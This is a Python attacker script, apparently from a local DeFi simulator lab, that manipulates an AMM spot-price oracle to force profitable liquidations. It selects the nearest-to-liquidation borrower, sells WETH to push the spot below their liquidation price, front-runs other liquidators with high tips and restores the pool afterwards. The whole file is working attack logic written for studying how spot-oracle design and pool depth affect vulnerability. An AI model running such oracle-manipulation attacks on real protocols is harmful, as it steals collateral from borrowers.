#!/usr/bin/env python3
"""Task 2.3B: an attacker that manipulates the AMM spot oracle to force liquidations.

Run it from the simulator, with the lending market on the spot oracle:

    go run ./cmd/sim -spot-oracle -no-arb -pool-weth 100 -agent-weth 500 \
        -agent "attacker=.venv/bin/python3 pysdk/examples/oracle_attacker.py --once"

What it does (one attack):
  1. find the borrower whose liquidation price is closest above the current AMM spot;
  2. sell just enough WETH into the AMM to push the spot price below that borrower's
     health-factor-1 price (the oracle the lending market reads);
  3. liquidate the borrower before the price recovers (high tip to win the race);
  4. optionally buy the WETH back to restore the pool (--restore).

The attack is profitable only if the 5% liquidation bonus (plus the borrower's
collateral) exceeds the round-trip AMM fee and price impact. With a deeper pool the
same price move costs more, so pool depth is the independent variable in the sweep.

This is a *local lab* account: its key is derived from its name and is public.
"""
import argparse
import math
import os
import sys
import time

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), ".."))
from defichain import World, Reverted, from_wei, to_wei  # noqa: E402

LIQ_THRESHOLD = 0.80  # Lending.LIQ_THRESHOLD_BPS / 10000
BONUS = 1.05          # Lending.LIQ_BONUS_BPS
CLOSE = 0.50          # Lending.CLOSE_FACTOR_BPS / 10000


def amount_out(amount_in: float, reserve_in: float, reserve_out: float) -> float:
    """Exactly AMM.getAmountOut, in token units (0.3% fee)."""
    if amount_in <= 0 or reserve_in <= 0 or reserve_out <= 0:
        return 0.0
    x = amount_in * 0.997
    return reserve_out * x / (reserve_in + x)


def weth_to_move_spot_to(w: World, target: float) -> float:
    """WETH to sell so that the pool's post-trade spot price is `target` (binary search)."""
    r_weth, r_usd = (from_wei(x) for x in w.reserves())
    if target >= r_usd / r_weth:
        return 0.0
    lo, hi = 0.0, max(0.0, w.holdings()["weth"] * 0.995)
    for _ in range(80):
        mid = (lo + hi) / 2
        out = amount_out(mid, r_weth, r_usd)
        price = (r_usd - out) / (r_weth + mid)
        if price > target:
            lo = mid
        else:
            hi = mid
    return hi


def usd_to_buy_weth(w: World, want_weth: float) -> float:
    """USD to spend so the AMM returns at least `want_weth` (binary search)."""
    r_weth, r_usd = (from_wei(x) for x in w.reserves())
    lo, hi = 0.0, w.holdings()["usd"] * 0.995
    for _ in range(80):
        mid = (lo + hi) / 2
        if amount_out(mid, r_usd, r_weth) < want_weth:
            lo = mid
        else:
            hi = mid
    return hi


def restore_pool(w: World, need: float, tip: float, actions: list) -> None:
    """Buy back `need` WETH after a sell, so the attack is not a free directional bet."""
    usd = usd_to_buy_weth(w, need)
    if usd <= 0:
        return
    w.buy_weth(usd, slippage=0.10, tip_gwei=tip)
    actions.append({"action": "buy_weth", "amount_usd": round(usd, 2), "why": "restore the pool"})
    print(f"[{w.name}] restored pool with {usd:.0f} USD", flush=True)


def candidate_targets(w: World):
    """Borrowers with debt, and the oracle price at which their health factor hits 1."""
    out = []
    for user in w.borrowers():
        h = w.holdings(user)
        if h["debt"] <= 0 or h["collateral"] <= 0:
            continue
        p_liq = h["debt"] / (LIQ_THRESHOLD * h["collateral"])
        out.append({"user": user, "p_liq": p_liq, **h})
    return out


def choose_target(w: World, safety: float, max_weth: float):
    """Pick the borrower with the smallest required price move that we can afford."""
    p = w.prices()
    spot = p["lending"]
    best = None
    for c in candidate_targets(w):
        target = c["p_liq"] * (1.0 - safety)
        if target <= 0:
            continue
        need = weth_to_move_spot_to(w, target)
        if need > max_weth:
            continue
        # Expected gross profit of a maximal liquidation at the manipulated price.
        repay = min(c["debt"] * CLOSE, c["collateral"] * target / BONUS * 0.999)
        seized = min(repay * BONUS / target, c["collateral"])
        gross = seized * (p["exchange"] or p["oracle"]) - repay
        if best is None or need < best["need"]:
            best = {"target": target, "need": need, "repay": repay,
                    "seized": seized, "gross": gross, **c}
    return best


def attack(w: World, args):
    p = w.prices()
    truth = p["exchange"] or p["oracle"]
    before = w.net_worth(truth)
    max_weth = w.holdings()["weth"] * 0.99
    c = choose_target(w, args.safety, max_weth)
    if c is None:
        w.log_decision([], "no affordable target: the pool is too deep or no borrower is close",
                       oracle=p["lending"], pool=p["pool"], truth=truth, before=before)
        print(f"[{w.name}] no affordable target (pool {p['pool']:.1f}, lender {p['lending']:.1f})", flush=True)
        return False

    print(f"[{w.name}] target {c['user'][:10]}: debt {c['debt']:.0f}, collateral {c['collateral']:.1f}, "
          f"liq price {c['p_liq']:.1f}; push spot {p['lending']:.1f} -> {c['target']:.1f} "
          f"with {c['need']:.2f} WETH; expected gross {c['gross']:.0f}", flush=True)

    actions = []
    sold = False
    try:
        # 1. Sell WETH: high tip so this is in the next block. The pool is now cheap.
        w.sell_weth(c["need"], slippage=0.10, tip_gwei=args.tip)
        sold = True
        actions.append({"action": "sell_weth", "amount_weth": round(c["need"], 6),
                        "why": "push spot below liquidation price"})

        # --hold keeps the pool down before liquidating.  With no arbitrageur this is a
        # sustained manipulation: a TWAP will eventually follow, a spot oracle follows at
        # once.  The sleep is the experiment, not a bug.
        if args.hold > 0:
            time.sleep(args.hold)
        oracle_now = w.prices()
        label = f"after hold {args.hold:.0f}s" if args.hold else "after sell"
        print(f"[{w.name}] oracle {label}: {oracle_now['lending']:.1f} "
              f"(target {c['target']:.1f}, spot {oracle_now['pool']:.1f})", flush=True)

        # A TWAP (or a very deep pool) may not follow the spot move. Restore and stop.
        if oracle_now["lending"] >= c["p_liq"]:
            if args.restore:
                restore_pool(w, c["need"], args.tip, actions)
            w.log_decision(actions, "oracle resisted the spot move",
                           resisted=True, hold=args.hold, p_liq=c["p_liq"],
                           oracle=oracle_now["lending"], pool=oracle_now["pool"], truth=truth)
            print(f"[{w.name}] oracle resisted: {oracle_now['lending']:.1f} >= {c['p_liq']:.1f}", flush=True)
            return False

        # 2. Liquidate immediately, with an even higher tip to beat the built-in liquidator.
        repay = min(c["repay"], w.holdings()["usd"] * 0.99)
        # World.liquidate() has no tip argument, so send the call directly to prioritise it.
        w.call(w.lending.functions.liquidate(w.w3.to_checksum_address(c["user"]), to_wei(repay)),
               tip_gwei=args.tip * 2)
        actions.append({"action": "liquidate", "user": c["user"], "repay_usd": round(repay, 2)})
        print(f"[{w.name}] liquidated, repaid {repay:.0f} USD", flush=True)

        # 3. Restore the pool: buy back the WETH we sold (the attacker keeps the seized WETH).
        if args.restore:
            restore_pool(w, c["need"], args.tip, actions)
    except Reverted as e:
        if sold and args.restore:
            try:
                restore_pool(w, c["need"], args.tip, actions)
            except Exception as e2:  # a failed restore must not hide the original error
                print(f"[{w.name}] restore failed: {e2}", flush=True)
        w.log_decision(actions, f"attack reverted: {e.reason}", error=True)
        print(f"[{w.name}] attack reverted: {e}", flush=True)
        return False

    after = w.net_worth(truth)
    p2 = w.prices()
    profit = after - before
    w.log_decision(actions, "spot-oracle liquidation attack", before=before, after=after,
                   profit=profit, target=c["target"], p_liq=c["p_liq"], need=c["need"],
                   gross=c["gross"], hold=args.hold, oracle_before=p["lending"],
                   oracle_after=p2["lending"], pool_before=p["pool"], pool_after=p2["pool"],
                   truth=truth)
    print(f"[{w.name}] attack pnl {profit:+.0f} USD (before {before:.0f}, after {after:.0f}); "
          f"spot {p2['lending']:.1f}", flush=True)
    return True


def main():
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--once", action="store_true", help="attack once and exit")
    ap.add_argument("--every", type=float, default=5.0, help="seconds between attempts (without --once)")
    ap.add_argument("--safety", type=float, default=0.02, help="push this fraction below the liquidation price")
    ap.add_argument("--tip", type=float, default=20.0, help="tip in gwei for the sell/buy; liquidate uses 2x")
    ap.add_argument("--restore", action="store_true", help="buy back the sold WETH after liquidating")
    ap.add_argument("--hold", type=float, default=0.0,
                    help="keep the manipulated price down this many seconds before liquidating")
    ap.add_argument("--delay", type=float, default=0.0, help="wait before the first attack")
    args = ap.parse_args()

    w = World.from_env()
    w.approve_all()
    print(f"[{w.name}] {w.address} starting with {w.holdings()}", flush=True)
    if args.delay:
        time.sleep(args.delay)
    if args.once:
        ok = attack(w, args)
        print(f"[{w.name}] done ({'success' if ok else 'no attack'}), net worth {w.net_worth():.0f}", flush=True)
        return
    w.run(lambda world: attack(world, args), every=args.every)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        # The simulator sends SIGINT at the end of the run.  If a transaction is still
        # waiting, exit quietly instead of printing a traceback into the agent log.
        print("[attacker] interrupted by the simulator", flush=True)
